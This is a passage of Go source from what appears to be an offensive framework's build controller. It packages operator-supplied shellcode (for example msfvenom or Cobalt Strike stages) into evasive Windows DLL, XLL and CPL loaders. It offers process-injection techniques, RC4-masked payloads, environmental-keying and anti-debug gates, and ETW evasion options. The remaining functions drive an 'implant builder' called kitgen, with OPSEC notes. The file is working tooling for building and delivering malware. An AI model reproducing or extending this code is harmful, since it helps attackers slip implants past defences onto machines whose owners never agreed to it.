	staged := filepath.Join(hostOut, inName)
	if err := os.Rename(staged, outPath); err != nil {
		data, rerr := os.ReadFile(staged)
		if rerr != nil {
			return fmt.Errorf("docker build produced no artifact in the shared out dir (%s): %w", staged, rerr)
		}
		if werr := os.WriteFile(outPath, data, 0o755); werr != nil {
			return fmt.Errorf("stage artifact to %s: %w", outPath, werr)
		}
	}
	return finishArtifact(req, outPath, emit)
}

// scLoaderRC4Key is the RC4 key loaderpack.Encode uses to mask the shellcode blob.
// It MUST match loader/sc/entry.nim's `rc4key {.strdefine.}` default (and the nim
// loader's rd_loader.nim / kitgen builder.go defaultLoaderRC4Key) so the baked
// loader can recover the payload. RC4 here is OBFUSCATION, not confidentiality —
// the key ships inside the loader (pkg/loaderpack threat-model note).
const scLoaderRC4Key = "sync-mesh/loader/rc4/v1"

// validSCFormats / validSCTechniques are the driver's fail-closed gates: an unknown
// value is refused here, before anything is shelled out (loader/sc/build.sh then
// re-validates its own argv).
//
// validSCTechniques DOES mirror build.sh's VALID_TECH, and sctechnique_parity_test.go
// asserts that across all five places the technique names are written down.
//
// validSCFormats DOES NOT mirror build.sh's VALID_FMT. build.sh:61 accepts a fourth
// format, `exe`; this map holds three, and controller/scload_test.go asserts the
// rejection of `exe` as an "unknown format", so the divergence is currently pinned
// by a test. That divergence is UNRESOLVED, not a decision — do not read this
// comment as a rationale for it. What evidence there is runs the other way: build.sh
// builds the format, pkg/scfit/scfit.go records the `exe` container as TierExecuted
// *via loader/sc*, and docs/wiki/Verification-Status.md records an EXE executed on
// Windows Server 2019. Accepting `exe` here is therefore the likely correct fix, and
// it is a separate change because it moves four surfaces at once: this map, that
// test's expectation, static/evasion.gohtml's `sc-format` select (which offers three),
// and the parity guard, which would have to grow a format arm to keep the new
// agreement honest.
var (
	validSCFormats    = map[string]bool{"dll": true, "xll": true, "cpl": true}
	validSCTechniques = map[string]bool{"local_mapping": true, "hijack_thread": true,
		"remote_thread": true, "remote_mapping": true, "early_cascade": true,
		"pool_direct": true, "callback_enum": true}
)

// runShellcodeLoader wraps operator-supplied shellcode into an evasive native Windows
// x64 loader (XLL/DLL/CPL) via the IN-TREE Nim generator in loader/sc. It replaces the
// former arm's-length ZigStrike integration: no external GPL checkout, no
// $RD_ZIGSTRIKE_DIR, and the environmental-keying gates (TPM / domain-join / RAM / CPU /
// debugger / hostname / username) are now DRIVEN natively through loader/sc/gates.nim
// instead of refused. The posted shellcode is packed with pkg/loaderpack (the exact
// Go↔Nim decode contract the nim-loader uses) into a temp blob in the job workDir, which
// loader/sc/build.sh staticReads via -d:embed. BYO shellcode only — auto-generating a
// rascal shellcode stager stays a documented rest-gap. HONESTY: a build made here is
// compile-/export-verified and nothing more. Detonation is a separate measurement, and
// it has happened for six of the seven techniques and for three of the four formats on
// Windows Server 2019; callback_enum has not been detonated and the XLL's own Excel
// loading path is untested (loader/sc/README.md, "What has run, and where").
func runShellcodeLoader(ctx context.Context, req *buildRequest, outDir string, emit func(buildEvent)) (string, error) {
	// The kitgen/rascal pipeline stages do not apply to a shellcode wrap.
	for _, s := range []string{stageKitgen, stageToolchain, stageWorkspace, stagePermute} {
		emit(buildEvent{Type: "stage", Stage: s, State: "skipped", Detail: "shellcode: the in-tree loader/sc generator drives the build"})
	}

	if req.ShellcodePath == "" {
		emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "failed",
			Detail: "no shellcode supplied (BYO: donut of a stager, msfvenom, a Cobalt/Sliver stage)"})
		return "", fmt.Errorf("shellcode mode needs a shellcode file (BYO)")
	}

	format := strings.TrimSpace(req.Format)
	if format == "" {
		format = "dll"
	}
	technique := strings.TrimSpace(req.Technique)
	if technique == "" {
		technique = "local_mapping"
	}
	if !validSCFormats[format] {
		emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "failed", Detail: "unknown format: " + format + " (want dll|xll|cpl)"})
		return "", fmt.Errorf("shellcode loader: unknown format %q (want dll|xll|cpl)", format)
	}
	if !validSCTechniques[technique] {
		emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "failed", Detail: "unknown technique: " + technique})
		return "", fmt.Errorf("shellcode loader: unknown technique %q", technique)
	}

	root, err := findRepoRoot()
	if err != nil {
		return "", err
	}
	build := filepath.Join(root, "loader", "sc", "build.sh")
	if _, err := os.Stat(build); err != nil {
		return "", fmt.Errorf("shellcode loader generator missing at %s: %w", build, err)
	}
	// Honest build-host preflight: the loader cross-compiles with nim + mingw (same
	// toolchain as loader/nim; the docker builder image carries neither). Surface the
	// missing tool rather than let build.sh fail opaquely mid-stream.
	if _, err := exec.LookPath("nim"); err != nil {
		emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "failed",
			Detail: "nim not on PATH — the in-tree shellcode loader needs nim + mingw-w64 on the build host (brew install nim mingw-w64); the docker builder image has neither"})
		return "", fmt.Errorf("shellcode loader needs nim on the build host: %w", err)
	}
	if _, err := exec.LookPath("x86_64-w64-mingw32-gcc"); err != nil {
		emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "failed",
			Detail: "x86_64-w64-mingw32-gcc not on PATH — install mingw-w64 (brew install mingw-w64) for the windows/amd64 target"})
		return "", fmt.Errorf("shellcode loader needs mingw-w64 on the build host: %w", err)
	}

	// Pack the shellcode into a loaderpack blob (RC4-masked, length-framed, raw
	// disguise) next to the decoded shellcode in the job workDir. Both are swept with
	// the job; neither the shellcode nor the blob is ever logged.
	rawSC, err := os.ReadFile(req.ShellcodePath)
	if err != nil {
		return "", fmt.Errorf("shellcode loader: read shellcode: %w", err)
	}
	if len(rawSC) == 0 {
		emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "failed", Detail: "shellcode file is empty"})
		return "", fmt.Errorf("shellcode loader: shellcode is empty")
	}
	blob, err := loaderpack.Encode(rawSC, []byte(scLoaderRC4Key), loaderpack.DisguiseRaw)
	if err != nil {
		return "", fmt.Errorf("shellcode loader: pack shellcode: %w", err)
	}
	blobPath := filepath.Join(filepath.Dir(req.ShellcodePath), "loader.blob")
	if err := os.WriteFile(blobPath, blob, 0o600); err != nil {
		return "", fmt.Errorf("shellcode loader: write blob: %w", err)
	}

	outPath := filepath.Join(outDir, "loader."+format)
	args := []string{build, "--embed", blobPath, "--format", format,
		"--technique", technique, "--out", outPath}
	// Environmental-keying gates → loader/sc/build.sh flags (opt-in; absent = skipped).
	if req.GateDomainJoined {
		args = append(args, "--gate-domain")
	}
	if req.GateTpm {
		args = append(args, "--gate-tpm")
	}
	if req.GateMinRamMb > 0 {
		args = append(args, "--gate-min-ram", strconv.Itoa(req.GateMinRamMb))
	}
	if req.GateMinCpus > 0 {
		args = append(args, "--gate-min-cpus", strconv.Itoa(req.GateMinCpus))
	}
	if req.GateAbortIfDebugged {
		args = append(args, "--gate-debugged")
	}
	if req.GateHostname != "" {
		args = append(args, "--gate-hostname", req.GateHostname)
	}
	if req.GateUsername != "" {
		args = append(args, "--gate-username", req.GateUsername)
	}
	if req.ProcName != "" {
		args = append(args, "--proc-name", req.ProcName)
	}
	// Clean-stack proxy for the pool_direct RX flip (ETW-TI). --proxy-callback
	// implies --proxy-load in build.sh; we pass both explicitly when set.
	if req.ProxyLoad || req.ProxyCallback != "" {
		args = append(args, "--proxy-load")
	}
	if req.ProxyCallback != "" {
		args = append(args, "--proxy-callback", req.ProxyCallback)
	}

	cmd := exec.CommandContext(ctx, build, args[1:]...)
	cmd.Dir = filepath.Join(root, "loader", "sc")
	emit(buildEvent{Type: "stage", Stage: stageSCLoad, State: "running",
		Detail: fmt.Sprintf("in-tree loader/sc: %s / %s loader (BYO shellcode; compile/export-verified, not detonated)", format, technique)})
	if err := streamOnly(cmd, req, emit, stageSCLoad); err != nil {
		return "", err
	}
	return outPath, finishArtifact(req, outPath, emit)
}

// --- process streaming -------------------------------------------------------

// streamProcess runs a kitgen `generate` and maps its stdout markers to pipeline
// stage transitions while forwarding (redacted) log lines. On clean exit it emits
// the terminal `done` from the produced artifact.
func streamProcess(cmd *exec.Cmd, req *buildRequest, outPath string, emit func(buildEvent)) error {
	// The stage the process is currently in (for failed-on-error attribution).
	cur := ""
	mark := func(stage, detail string) {
		if cur != "" && cur != stage {
			emit(buildEvent{Type: "stage", Stage: cur, State: "done"})
		}
		cur = stage
		emit(buildEvent{Type: "stage", Stage: stage, State: "running", Detail: detail})
	}
	onLine := func(line string) {
		switch {
		case strings.Contains(line, "Checking toolchain"):
			mark(stageToolchain, "")
		case strings.Contains(line, "Preparing workspace"):
			mark(stageWorkspace, "")
		case strings.Contains(line, "Applying binary permutation"):
			mark(stagePermute, "")
		case strings.Contains(line, "Building rascal payload for the loader"):
			mark(stageCompile, "nim-loader: building the embedded rascal")
		case compileRE.MatchString(line):
			if cur != stageCompile {
				mark(stageCompile, "")
			}
			return // swallow the repetitive compile animation frames
		case strings.Contains(line, "Cross-compiling Nim loader"):
			mark(stageNimWrap, "")
		case strings.Contains(line, "Cleaning binary metadata"):
			mark(stageMutate, "")
		case strings.Contains(line, "Packaged .app bundle"):
			mark(stageAppBundle, "")
		case strings.HasPrefix(strings.TrimSpace(line), "[✓]"):
			if cur != "" {
				emit(buildEvent{Type: "stage", Stage: cur, State: "done"})
				cur = ""
			}
		}
		emit(buildEvent{Type: "log", Line: line})
	}
	if err := pumpProcess(cmd, onLine); err != nil {
		if cur != "" {
			emit(buildEvent{Type: "stage", Stage: cur, State: "failed"})
		}
		return err
	}
	if cur != "" {
		emit(buildEvent{Type: "stage", Stage: cur, State: "done"})
	}
	return finishArtifact(req, outPath, emit)
}

// streamOnly runs cmd and forwards its (redacted) output as log lines attributed
// to the given stage on failure. It does NOT emit the terminal done (the caller
// does), so it composes for the raw-host/docker multi-command flows.
func streamOnly(cmd *exec.Cmd, req *buildRequest, emit func(buildEvent), stage string) error {
	err := pumpProcess(cmd, func(line string) { emit(buildEvent{Type: "log", Line: line}) })
	if err != nil {
		emit(buildEvent{Type: "stage", Stage: stage, State: "failed"})
		return err
	}
	emit(buildEvent{Type: "stage", Stage: stage, State: "done"})
	return nil
}

// pumpProcess runs cmd with merged stdout+stderr, splitting on \n AND \r (kitgen's
// compile animation uses \r), stripping ANSI and redacting any private-key line.
func pumpProcess(cmd *exec.Cmd, onLine func(string)) error {
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return err
	}
	cmd.Stderr = cmd.Stdout // merge; StdoutPipe set the writer end
	if err := cmd.Start(); err != nil {
		return fmt.Errorf("start build: %w", err)
	}
	scanner := bufio.NewScanner(stdout)
	scanner.Buffer(make([]byte, 64*1024), 4*1024*1024)
	scanner.Split(scanLinesCR)
	for scanner.Scan() {
		line := redactLine(strings.TrimRight(ansiRE.ReplaceAllString(scanner.Text(), ""), " \t"))
		if strings.TrimSpace(line) == "" {
			continue
		}
		onLine(line)
	}

	// SCANNER ERRORS ARE NOT EOF, AND TREATING THEM AS EOF HANGS THE BUILD.
	//
	// The loop above ends for two different reasons and used to be written as
	// if it only ended for one. On EOF the child is done and `Wait` reaps it.
	// On an ERROR — `bufio.ErrTooLong` for a line past the 4 MiB cap, or a read
	// failure — the loop ALSO ends, but the child is still running and nothing
	// is draining its pipe any more. It then blocks on the next write to a full
	// pipe, `Wait` blocks on the child, and the build hangs with no error, no
	// further output and a stage still marked running. An operator sees a
	// pipeline that simply stopped.
	//
	// So: drain the rest of the pipe so the child can always finish writing and
	// exit, THEN report. The drained bytes are deliberately discarded — the log
	// is already truncated at that point and the honest thing is to say so once,
	// not to resume mid-line as if nothing had happened.
	if serr := scanner.Err(); serr != nil {
		onLine("[!] build output truncated: " + serr.Error() +
			" — the log above is incomplete; the build itself was not interrupted")
		_, _ = io.Copy(io.Discard, stdout)
		if werr := cmd.Wait(); werr != nil {
			return fmt.Errorf("build exited with error: %w (after its output could not be read: %v)", werr, serr)
		}
		return fmt.Errorf("could not read the build's output: %w", serr)
	}

	if err := cmd.Wait(); err != nil {
		return fmt.Errorf("build exited with error: %w", err)
	}
	return nil
}

// scanLinesCR splits on \n or \r so terminal-style \r progress redraws become
// discrete tokens instead of one buffered blob.
func scanLinesCR(data []byte, atEOF bool) (advance int, token []byte, err error) {
	for i, b := range data {
		if b == '\n' || b == '\r' {
			return i + 1, data[:i], nil
		}
	}
	if atEOF && len(data) > 0 {
		return len(data), data, nil
	}
	return 0, nil, nil
}

// redactLine masks an operator private key if it ever reaches the log stream
// (belt-and-suspenders: we already pass only the public key to kitgen).
func redactLine(line string) string {
	if privKeyRE.MatchString(line) {
		return privB64RE.ReplaceAllString(line, "***REDACTED***")
	}
	return line
}

// finishArtifact stat+hashes the built file and emits the terminal done event.
//
// IT STREAMS THE HASH RATHER THAN READING THE ARTIFACT INTO MEMORY. This used
// to be `os.ReadFile` + `sha256.Sum256`, which holds the whole artifact in the
// controller's heap for as long as the hash takes. These artifacts are not
// small: a kitgen build measures ~110 MB, and `--variants 5` produces five of
// them in one run. io.Copy into the hasher reads it in 32 KiB chunks for the
// same digest, and the controller keeps serving its other endpoints while it
// does. The bytes were never needed as bytes — only their digest and length.
func finishArtifact(req *buildRequest, outPath string, emit func(buildEvent)) error {
	f, err := os.Open(outPath)
	if err != nil {
		return fmt.Errorf("build produced no artifact at %s: %w", outPath, err)
	}
	defer f.Close()
	h := sha256.New()
	n, err := io.Copy(h, f)
	if err != nil {
		return fmt.Errorf("read artifact %s: %w", outPath, err)
	}
	sum := h.Sum(nil)
	emit(buildEvent{
		Type:     "done",
		Stage:    stagePackage,
		State:    "done",
		Artifact: filepath.Base(outPath),
		Path:     outPath,
		Size:     n,
		SHA256:   hex.EncodeToString(sum),
	})
	// File the artefact's language for the topology chip. AFTER the terminal
	// event, so a ledger problem can never swallow the event the UI waits on.
	recordArtefactLanguage(req, outPath, hex.EncodeToString(sum), emit)
	return nil
}

// --- kitgen resolution -------------------------------------------------------

// resolveOrBuildKitgen returns a runnable kitgen: an existing binary (explicit
// controller config or PATH), else builds ./kitgen/ from the repo source. kitgen
// carries its own embedded Go toolchain, so once built it is self-contained.
func resolveOrBuildKitgen(ctx context.Context, emit func(buildEvent)) (string, error) {
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "running", Detail: "resolving kitgen"})
	if bin, err := resolveKitgen(""); err == nil {
		emit(buildEvent{Type: "log", Line: "[*] using kitgen on PATH: " + bin})
		return bin, nil
	}
	return buildKitgenFromSource(ctx, emit)
}

// buildKitgenFromSource builds ./kitgen/ from the repo into the cache dir.
//
// SPLIT OUT OF resolveOrBuildKitgen so the flag-compatibility gate below has
// somewhere to fall back TO. The messages say "no usable kitgen" rather than
// "kitgen not on PATH", because this function now has two callers and only one
// of them got here because nothing was on PATH — the other got here because what
// was on PATH turned out to be older than the controller driving it.
func buildKitgenFromSource(ctx context.Context, emit func(buildEvent)) (string, error) {
	root, err := findRepoRoot()
	if err != nil {
		return "", fmt.Errorf("no usable kitgen and the repo root was not found (%v) — put a current kitgen on PATH or use the release-download strategy", err)
	}
	goBin, err := exec.LookPath("go")
	if err != nil {
		return "", fmt.Errorf("no usable kitgen and `go` is not available to build one: %w", err)
	}
	out := filepath.Join(kitgenCacheDir(), "kitgen")
	if err := os.MkdirAll(filepath.Dir(out), 0o755); err != nil {
		return "", err
	}
	emit(buildEvent{Type: "log", Line: "[*] building kitgen from source (./kitgen/) — one-time, needs the embedded assets"})
	cmd := exec.CommandContext(ctx, goBin, "build", "-o", out, "./kitgen/")
	cmd.Dir = root
	if err := streamOnly(cmd, &buildRequest{}, emit, stageKitgen); err != nil {
		return "", fmt.Errorf("build kitgen: %w (kitgen needs assets/source.tar.gz + assets/toolchain.* — run `make kitgen` once)", err)
	}
	return out, nil
}

// --- kitgen flag compatibility ----------------------------------------------

// THE DEFECT THIS CLOSES, measured on an operator's build station:
//
//	[*] using kitgen on PATH: /usr/local/bin/kitgen
//	unknown flag: --transport
//	✗ build exited with error: exit status 1
//
// resolveOrBuildKitgen returned the first kitgen on PATH and nothing asked it
// what it could do, so an install predating 0f6b8c3b silently outranked the
// source tree and then rejected a flag this controller has emitted since that
// same commit. The rule lives in pkg/buildreq (pure, tested against a stated
// help text); this is the impure half that runs the binary.
//
// IT GATES ON THE ARGV, NOT ON A VERSION. kitgen's `const version` is not bumped
// per feature, so the stale binary and the current source both answer
// `kitgen v1.1.0`; and it is not bumped per flag either, so only the flags
// themselves can answer the question. Checking the argv also means this covers
// release-download — whose asset is pinned at releaseVersion and can be just as
// stale — and every flag added later, with nothing to keep in sync.

// kitgenGenerateHelp asks a resolved kitgen which generate flags it declares.
// The ANSI banner kitgen prints above its usage is stripped, because the rule
// anchors on the two spaces of the flag column.
//
// probeTimeout is buildpreflight.go's: two seconds is ample for a local binary
// to print its usage, and a kitgen that cannot manage that is reported as
// unverifiable rather than allowed to hang a build.
func kitgenGenerateHelp(ctx context.Context, bin string) (string, error) {
	ctx, cancel := context.WithTimeout(ctx, probeTimeout)
	defer cancel()
	out, err := exec.CommandContext(ctx, bin, "generate", "--help").CombinedOutput()
	if err != nil {
		return "", err
	}
	return ansiRE.ReplaceAllString(string(out), ""), nil
}

// ensureKitgenUnderstands returns a kitgen that accepts every flag in args:
// either the one it was given, or a fresh build from the repo when that one is
// too old. It fails rather than build something other than what was asked for.
//
// WHY IT REFUSES INSTEAD OF DROPPING THE FLAG. Dropping --transport from the
// argv would produce a BUILD — a plain-TCP kit under the name of a relay one,
// handed to an operator who asked for `rly` and has no reason to look again.
// For an implant builder a silently different artefact is worse than no
// artefact, so an unsupported flag stops the build.
//
// A FAILED PROBE IS NOT A VERDICT. If the binary cannot be asked at all, the
// build proceeds exactly as it did before this gate existed and says so. The
// gate only acts on positive evidence: a help text that listed other flags and
// not this one.
func ensureKitgenUnderstands(ctx context.Context, bin string, args []string, emit func(buildEvent)) (string, error) {
	help, err := kitgenGenerateHelp(ctx, bin)
	if err != nil {
		emit(buildEvent{Type: "log", Line: "[!] could not ask " + bin +
			" which generate flags it supports (" + err.Error() + ") — building anyway, unverified"})
		return bin, nil
	}
	missing := buildreq.UnsupportedKitgenFlags(help, args)
	if len(missing) == 0 {
		return bin, nil
	}
	list := strings.Join(missing, " ")

	emit(buildEvent{Type: "log", Line: "[!] " + bin + " does not support " + list +
		" — it is OLDER than this controller (kitgen reports the same version either way, so " +
		"the flags are what tell them apart); not using it"})

	fresh, berr := buildKitgenFromSource(ctx, emit)
	if berr != nil {
		return "", fmt.Errorf("the kitgen at %s does not support %s and a current one could not be built: %w"+
			" — rebuild the installed one with `go build -o %s ./kitgen/` from the repo", bin, list, berr, bin)
	}

	// PROVE THE REPLACEMENT HELPS, rather than assuming a source build is by
	// definition current. If the repo's own kitgen does not take the flag
	// either, the disagreement is between the controller and the source tree —
	// a different defect, and one an operator cannot fix by reinstalling.
	if freshHelp, ferr := kitgenGenerateHelp(ctx, fresh); ferr == nil {
		if still := buildreq.UnsupportedKitgenFlags(freshHelp, args); len(still) > 0 {
			return "", fmt.Errorf("kitgen built from this repo's source does not support %s either: "+
				"the controller is passing a flag ./kitgen/ does not implement, which no reinstall fixes",
				strings.Join(still, " "))
		}
	}
	emit(buildEvent{Type: "log", Line: "[*] using the kitgen built from source instead: " + fresh})
	return fresh, nil
}

func kitgenCacheDir() string {
	home, err := os.UserHomeDir()
	if err != nil || home == "" {
		home = os.TempDir()
	}
	return filepath.Join(home, ".cache", "rd-kitgen")
}

// findRepoRoot walks up from the working directory looking for the module's go.mod.
func findRepoRoot() (string, error) {
	dir, err := os.Getwd()
	if err != nil {
		return "", err
	}
	for {
		gomod := filepath.Join(dir, "go.mod")
		if data, err := os.ReadFile(gomod); err == nil && strings.Contains(string(data), "module internal/sync-mesh") {
			return dir, nil
		}
		parent := filepath.Dir(dir)
		if parent == dir {
			return "", fmt.Errorf("go.mod (module internal/sync-mesh) not found above %q", dir)
		}
		dir = parent
	}
}

// --- release download --------------------------------------------------------

// ensureReleaseKitgen downloads a prebuilt kitgen for the HOST platform from the
// GitHub Release and verifies it against checksums.txt, caching it locally. The
// builder then cross-compiles from that host binary like host-kitgen. Requires
// network — an OPSEC deanon risk the UI warns about. Modeled on the remote-asset
// fetch in pkg/bof/armory/remote.go.
func ensureReleaseKitgen(ctx context.Context, emit func(buildEvent)) (string, error) {
	emit(buildEvent{Type: "stage", Stage: stageKitgen, State: "running", Detail: "release-download: fetching prebuilt kitgen"})
	hostOS, hostArch := goHostOSArch()
	asset := fmt.Sprintf("kitgen-%s-%s", hostOS, hostArch)
	if hostOS == "windows" {
		asset += ".exe"
	}
	cached := filepath.Join(kitgenCacheDir(), releaseVersion, asset)
	if _, err := os.Stat(cached); err == nil {
		emit(buildEvent{Type: "log", Line: "[*] using cached release kitgen: " + cached})
		return cached, nil
	}
	base := fmt.Sprintf("https://github.com/%s/releases/download/%s", releaseRepo, releaseVersion)
	emit(buildEvent{Type: "log", Line: "[!] network fetch from " + base + " — OPSEC: this reaches out to GitHub from the operator host"})

	want, err := fetchChecksum(ctx, base+"/checksums.txt", asset)
	if err != nil {
		return "", fmt.Errorf("release checksums: %w (no reachable %s release, or asset %q not published)", err, releaseVersion, asset)
	}
	data, err := httpGet(ctx, base+"/"+asset)
	if err != nil {
		return "", fmt.Errorf("download %s: %w", asset, err)
	}
	got := sha256.Sum256(data)
	if hex.EncodeToString(got[:]) != want {
		return "", fmt.Errorf("release kitgen checksum mismatch for %s (refusing to run an unverified binary)", asset)
	}
	if err := os.MkdirAll(filepath.Dir(cached), 0o755); err != nil {
		return "", err
	}
	if err := os.WriteFile(cached, data, 0o755); err != nil {
		return "", err
	}
	emit(buildEvent{Type: "log", Line: "[*] verified + cached release kitgen: " + cached})
	return cached, nil
}

func fetchChecksum(ctx context.Context, url, asset string) (string, error) {
	data, err := httpGet(ctx, url)
	if err != nil {
		return "", err
	}
	for _, ln := range strings.Split(string(data), "\n") {
		f := strings.Fields(ln)
		if len(f) == 2 && (f[1] == asset || strings.HasSuffix(f[1], "/"+asset)) {
			return strings.ToLower(f[0]), nil
		}
	}
	return "", fmt.Errorf("asset %q not listed in checksums.txt", asset)
}

func httpGet(ctx context.Context, url string) ([]byte, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, url, nil)
	if err != nil {
		return nil, err
	}
	cl := &http.Client{Timeout: 90 * time.Second}
	resp, err := cl.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("GET %s: %s", url, resp.Status)
	}
	return io.ReadAll(io.LimitReader(resp.Body, 200<<20))
}
